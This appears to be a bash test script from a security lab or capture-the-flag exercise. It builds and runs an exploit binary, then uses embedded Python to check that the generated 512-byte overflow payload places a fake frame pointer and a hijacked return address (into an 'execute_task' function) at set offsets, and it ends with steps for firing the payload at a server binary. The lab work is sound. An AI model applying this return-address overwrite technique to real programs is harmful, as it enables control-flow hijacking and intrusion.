#!/bin/bash
set -e

cd "$(dirname "$0")/lab/EC"
make clean && make

echo "[+] Checking payload generation..."
./exploit

python3 - <<'PY'
data = open("/shared/config.data", "rb").read()
p = data.split(b"=", 1)[1].split(b"\n", 1)[0]
assert len(p) == 512, len(p)
rbp = int.from_bytes(p[96:104], "little")
rip = int.from_bytes(p[104:112], "little")
print(f"fake_rbp=0x{rbp:x} ret=0x{rip:x}")
assert rbp == 0x4043a0, hex(rbp)
assert rip == 0x40141a, hex(rip)  # execute_task+5 (stack alignment)
print("[+] Payload structure OK")
PY

echo "[+] Done. For full test: cp IC/server_1 /shared/blogic, run ./exploit, touch exploit_done, run blogic"
